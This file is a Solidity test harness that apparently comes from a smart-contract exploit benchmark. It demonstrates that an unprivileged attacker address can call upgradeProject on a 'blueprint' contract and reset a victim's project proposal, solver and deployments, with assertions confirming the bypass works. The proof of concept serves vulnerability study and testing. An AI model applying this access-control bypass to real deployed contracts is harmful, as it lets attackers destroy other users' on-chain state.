// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0x1234);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setupProject(victim);
        _checkBefore();

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        _checkAfter();

        vm.prank(attacker);
        blueprint.upgradeProject(projectId);
        _checkAfter();
    }

    function _setupProject(address victim) private {
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "serverURL");
    }

    function _checkBefore() private {
        (address solver, bytes32 prop, ) = blueprint.getProjectInfo(projectId);
        assertTrue(prop != bytes32(0), "proposal not set");
        assertEq(solver, address(0), "solver not dummy");
    }

    function _checkAfter() private {
        (address solver, bytes32 prop, bytes32[] memory deps) = blueprint.getProjectInfo(projectId);
        assertEq(prop, bytes32(0), "proposal not reset");
        assertEq(solver, address(0), "solver not reset");
        assertEq(deps.length, 0, "deployment list not empty");
    }
}
